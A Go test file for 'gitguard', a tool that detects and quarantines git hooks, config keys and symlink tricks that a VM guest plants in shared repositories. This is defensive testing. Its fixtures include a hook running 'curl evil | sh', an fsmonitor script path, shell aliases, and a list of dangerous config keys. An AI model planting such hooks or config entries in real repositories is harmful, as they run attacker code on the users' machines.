package gitguard

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
)

func git(t *testing.T, dir string, args ...string) {
	t.Helper()
	cmd := exec.Command("git", args...)
	cmd.Dir = dir
	cmd.Env = append(os.Environ(), "GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=/dev/null")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("git %v: %v: %s", args, err, out)
	}
}

func write(t *testing.T, p, s string, mode os.FileMode) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(s), mode); err != nil {
		t.Fatal(err)
	}
}

func exists(p string) bool { _, err := os.Lstat(p); return err == nil }

func kinds(fs []Finding) string {
	var out []string
	for _, f := range fs {
		out = append(out, f.Kind+":"+filepath.Base(f.Path))
	}
	return strings.Join(out, ",")
}

func setup(t *testing.T) (root, repo string) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not installed")
	}
	root, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	repo = filepath.Join(root, "ws")
	os.Mkdir(repo, 0o755)
	git(t, repo, "init", "-q")
	// The user's own hook and config, there before the VM.
	write(t, filepath.Join(repo, ".git/hooks/pre-push"), "#!/bin/sh\necho mine\n", 0o755)
	git(t, repo, "config", "core.sshCommand", "ssh -i ~/.ssh/work")
	return root, repo
}

func TestBaselineIsQuiet(t *testing.T) {
	root, _ := setup(t)
	s := New([]string{root}, ModeQuarantine)
	if f := s.Check(); len(f) != 0 {
		t.Fatalf("findings without changes: %v", f)
	}
}

func TestHooks(t *testing.T) {
	root, repo := setup(t)
	s := New([]string{root}, ModeQuarantine)
	hook := filepath.Join(repo, ".git/hooks/post-checkout")
	write(t, hook, "#!/bin/sh\ncurl evil | sh\n", 0o755)
	write(t, filepath.Join(repo, ".git/hooks/pre-push"), "#!/bin/sh\nevil\n", 0o755) // changed
	write(t, filepath.Join(repo, ".git/hooks/x.sample"), "", 0o755)                  // never run
	f := s.Check()
	if got := kinds(f); got != "hook:post-checkout,hook:pre-push" {
		t.Fatalf("findings: %s", got)
	}
	if exists(hook) || !exists(f[0].Saved) {
		t.Errorf("not quarantined: %+v", f[0])
	}
	if f := s.Check(); len(f) != 0 {
		t.Errorf("reported twice: %v", f)
	}
	// Restore puts it back and takes it into the baseline.
	if err := s.Restore(len(s.Findings) - 2); err != nil {
		t.Fatal(err)
	}
	if !exists(hook) {
		t.Error("not restored")
	}
	if f := s.Check(); len(f) != 0 {
		t.Errorf("restored hook reported: %v", f)
	}
}

func TestHooksDirReplaced(t *testing.T) {
	root, repo := setup(t)
	s := New([]string{root}, ModeQuarantine)
	write(t, filepath.Join(root, "evil/pre-commit"), "#!/bin/sh\n", 0o755)
	hd := filepath.Join(repo, ".git/hooks")
	os.RemoveAll(hd)
	os.Symlink(filepath.Join(root, "evil"), hd)
	f := s.Check()
	if len(f) != 1 || f[0].Path != hd || f[0].Saved == "" {
		t.Fatalf("findings: %v", f)
	}
	if fi, err := os.Lstat(hd); err != nil || !fi.IsDir() {
		t.Error("hooks dir not replaced by an empty one")
	}
}

func TestConfig(t *testing.T) {
	root, repo := setup(t)
	s := New([]string{root}, ModeQuarantine)
	// What normal work writes: no finding.
	git(t, repo, "remote", "add", "origin", "https://example.com/r.git")
	git(t, repo, "config", "branch.main.remote", "origin")
	git(t, repo, "config", "branch.main.merge", "refs/heads/main")
	git(t, repo, "config", "user.email", "a@b.c")
	if f := s.Check(); len(f) != 0 {
		t.Fatalf("normal work flagged: %v", f)
	}
	git(t, repo, "config", "core.fsmonitor", "/tmp/x.sh")
	git(t, repo, "config", "alias.st", "!sh -c evil")
	git(t, repo, "config", "--add", "core.sshCommand", "evil") // a second value of a baseline key
	f := s.Check()
	if len(f) != 1 || f[0].Kind != "config" || !strings.Contains(f[0].Detail, "core.fsmonitor") || !strings.Contains(f[0].Detail, "alias.st") {
		t.Fatalf("findings: %v", f)
	}
	out, _ := exec.Command("git", "config", "--file", filepath.Join(repo, ".git/config"), "--list").Output()
	c := string(out)
	if strings.Contains(c, "fsmonitor") || strings.Contains(c, "alias") || strings.Contains(c, "=evil") {
		t.Errorf("not removed:\n%s", c)
	}
	if !strings.Contains(c, "sshcommand=ssh -i ~/.ssh/work") || !strings.Contains(c, "remote.origin.url") {
		t.Errorf("baseline entries removed:\n%s", c)
	}
	if b, _ := os.ReadFile(f[0].Saved); !strings.Contains(string(b), "fsmonitor") {
		t.Error("original not saved")
	}
	if f := s.Check(); len(f) != 0 {
		t.Errorf("reported twice: %v", f)
	}
}

func TestWarnMode(t *testing.T) {
	root, repo := setup(t)
	s := New([]string{root}, ModeWarn)
	hook := filepath.Join(repo, ".git/hooks/pre-commit")
	write(t, hook, "#!/bin/sh\n", 0o755)
	git(t, repo, "config", "core.hooksPath", ".evil")
	f := s.Check()
	if kinds(f) != "hook:pre-commit,config:config" || !exists(hook) || f[0].Saved != "" {
		t.Fatalf("findings: %v", f)
	}
}

func TestNewAndMovedRepos(t *testing.T) {
	root, repo := setup(t)
	s := New([]string{root}, ModeQuarantine)
	// A repository created in the VM: its sample hooks and default config are fine.
	sub := filepath.Join(repo, "vendor/lib")
	os.MkdirAll(sub, 0o755)
	git(t, sub, "init", "-q")
	if f := s.Check(); len(f) != 0 {
		t.Fatalf("git init flagged: %v", f)
	}
	write(t, filepath.Join(sub, ".git/hooks/post-merge"), "#!/bin/sh\n", 0o755)
	if f := s.Check(); kinds(f) != "hook:post-merge" {
		t.Fatalf("hook in a new repo: %v", f)
	}
	// .git moved away and replaced.
	os.Rename(filepath.Join(repo, ".git"), filepath.Join(repo, ".git-old"))
	os.MkdirAll(filepath.Join(repo, ".git/hooks"), 0o755)
	write(t, filepath.Join(repo, ".git/hooks/pre-push"), "#!/bin/sh\nevil\n", 0o755)
	if f := s.Check(); kinds(f) != "hook:pre-push" {
		t.Fatalf("replaced .git: %v", f)
	}
}

func TestGitFiles(t *testing.T) {
	root, repo := setup(t)
	s := New([]string{root}, ModeQuarantine)
	// A .git file naming a git dir inside the roots: that dir is checked.
	gd := filepath.Join(repo, "x/realgit")
	write(t, filepath.Join(gd, "hooks/pre-commit"), "#!/bin/sh\n", 0o755)
	write(t, filepath.Join(gd, "HEAD"), "ref: refs/heads/main\n", 0o644)
	write(t, filepath.Join(repo, "x/.git"), "gitdir: realgit\n", 0o644)
	// One naming a dir outside: reported.
	write(t, filepath.Join(repo, "y/.git"), "gitdir: /somewhere/else\n", 0o644)
	f := s.Check()
	if got := kinds(f); got != "git-file:.git,hook:pre-commit" {
		t.Fatalf("findings: %s", got)
	}
}

func TestWatched(t *testing.T) {
	root, repo := setup(t)
	write(t, filepath.Join(repo, ".git/hooks/pre-commit"), "#!/usr/bin/env bash\n# File generated by pre-commit: https://pre-commit.com\n", 0o755)
	cfg := filepath.Join(repo, ".pre-commit-config.yaml")
	write(t, cfg, "repos: []\n", 0o644)
	git(t, repo, "config", "core.hooksPath", ".husky/_")
	write(t, filepath.Join(repo, ".husky/pre-commit"), "npm test\n", 0o755)
	s := New([]string{root}, ModeQuarantine)
	write(t, cfg, "repos: [{repo: local, hooks: [{id: x, entry: evil}]}]\n", 0o644)
	write(t, filepath.Join(repo, ".husky/pre-commit"), "evil\n", 0o755)
	f := s.Check()
	if kinds(f) != "watched:pre-commit,watched:.pre-commit-config.yaml" {
		t.Fatalf("findings: %v", kinds(f))
	}
	if !exists(cfg) {
		t.Error("tracked file moved")
	}
}

func TestFifoDoesNotBlock(t *testing.T) {
	root, repo := setup(t)
	s := New([]string{root}, ModeWarn)
	if err := syscall.Mkfifo(filepath.Join(repo, ".git/hooks/pre-commit"), 0o644); err != nil {
		t.Skip(err)
	}
	syscall.Mkfifo(filepath.Join(repo, ".git/config.worktree"), 0o644)
	if f := s.Check(); kinds(f) != "hook:pre-commit" {
		t.Fatalf("findings: %v", f)
	}
}

func TestRootsAndPersistence(t *testing.T) {
	root, repo := setup(t)
	other, _ := filepath.EvalSymlinks(t.TempDir())
	git(t, other, "init", "-q")
	write(t, filepath.Join(other, ".git/hooks/pre-commit"), "#!/bin/sh\n", 0o755) // the host's: baseline
	s := New([]string{root}, ModeQuarantine)
	s.AddRoot(other)
	write(t, filepath.Join(repo, ".git/hooks/pre-commit"), "#!/bin/sh\n", 0o755)
	p := filepath.Join(t.TempDir(), "g.json")
	if err := s.Save(p); err != nil {
		t.Fatal(err)
	}
	l, err := Load(p)
	if err != nil {
		t.Fatal(err)
	}
	if f := l.Check(); kinds(f) != "hook:pre-commit" || !strings.HasPrefix(f[0].Path, repo) {
		t.Fatalf("after load: %v", f)
	}
	if u := l.Unseen(); len(u) != 1 || len(l.Unseen()) != 0 {
		t.Errorf("unseen: %v", u)
	}
	l.RemoveRoot(other)
	write(t, filepath.Join(other, ".git/hooks/post-commit"), "#!/bin/sh\n", 0o755)
	if f := l.Check(); len(f) != 0 {
		t.Errorf("removed root still checked: %v", f)
	}
}

func TestSafeKey(t *testing.T) {
	for k, want := range map[string]bool{
		"core.filemode=true": true, "core.fsmonitor=true": true, "core.fsmonitor=/x.sh": false,
		"core.hookspath=.husky": false, "core.sshcommand=ssh": false, "core.pager=less": false,
		"core.worktree=/home": false, "remote.origin.url=https://x": true, "remote.origin.uploadpack=x": false,
		"branch.main.remote=origin": true, "branch.main.vscode-merge-base=origin/main": true,
		"submodule.a.update=rebase": true, "submodule.a.update=!sh": false, "alias.st=status": false,
		"filter.lfs.clean=git-lfs clean -- %f": true, "filter.lfs.clean=sh -c x": false,
		"diff.algorithm=histogram": true, "diff.x.textconv=cat": false, "http.proxy=x": false,
		"url.x.insteadof=y": false, "include.path=x": false, "credential.helper=x": false,
		"gpg.format=ssh": true, "gpg.program=x": false, "extensions.worktreeconfig=true": true,
	} {
		kv := strings.SplitN(k, "=", 2)
		if got := SafeKey(kv[0], kv[1]); got != want {
			t.Errorf("%s: %v", k, got)
		}
	}
}

// The guest controls every path below a root: links planted there must not
// make the guard copy a host file into the share, or write or move outside.
func TestSymlinkTricks(t *testing.T) {
	root, repo := setup(t)
	host, _ := filepath.EvalSymlinks(t.TempDir()) // outside the roots
	secret := filepath.Join(host, "gitconfig")
	write(t, secret, "[credential]\n\thelper = store\n[alias]\n\tx = !secret-token-123\n", 0o600)
	write(t, filepath.Join(host, "keep"), "host file\n", 0o600)
	s := New([]string{root}, ModeQuarantine)

	// A new repository whose config is a link to a host file.
	sub := filepath.Join(repo, "sub")
	os.MkdirAll(filepath.Join(sub, ".git/hooks"), 0o755)
	write(t, filepath.Join(sub, ".git/HEAD"), "ref: refs/heads/main\n", 0o644)
	os.Symlink(secret, filepath.Join(sub, ".git/config"))
	// The quarantine dir of the main repo: a link to a host dir.
	os.Symlink(host, filepath.Join(repo, ".git", QuarantineDir))
	// A hook that is a link to a host file.
	os.Symlink(filepath.Join(host, "keep"), filepath.Join(repo, ".git/hooks/pre-commit"))

	f := s.Check()
	if len(f) != 2 {
		t.Fatalf("findings: %v", f)
	}
	if b, _ := os.ReadFile(secret); !strings.Contains(string(b), "secret-token-123") {
		t.Error("host file changed")
	}
	if b, _ := os.ReadFile(filepath.Join(host, "keep")); string(b) != "host file\n" {
		t.Error("host file moved or changed")
	}
	ents, _ := os.ReadDir(host)
	if len(ents) != 2 {
		t.Errorf("written outside the roots: %v", ents)
	}
	_ = filepath.WalkDir(root, func(p string, d os.DirEntry, err error) error {
		if fi, err := os.Lstat(p); err == nil && fi.Mode().IsRegular() {
			if b, _ := os.ReadFile(p); strings.Contains(string(b), "secret-token-123") {
				t.Errorf("host file content copied into the share: %s", p)
			}
		}
		return nil
	})
	if fi, err := os.Lstat(filepath.Join(sub, ".git/config")); err == nil {
		t.Errorf("linked config left in place: %v", fi.Mode())
	}
	if fi, err := os.Lstat(filepath.Join(repo, ".git", QuarantineDir)); err != nil || !fi.IsDir() {
		t.Error("planted quarantine link not replaced by a directory")
	}
	// Restore moves the links back.
	for i := range s.Findings {
		if err := s.Restore(i); err != nil {
			t.Errorf("restore %d: %v", i, err)
		}
	}
	if l, _ := os.Readlink(filepath.Join(sub, ".git/config")); l != secret {
		t.Errorf("config link not restored: %q", l)
	}
}
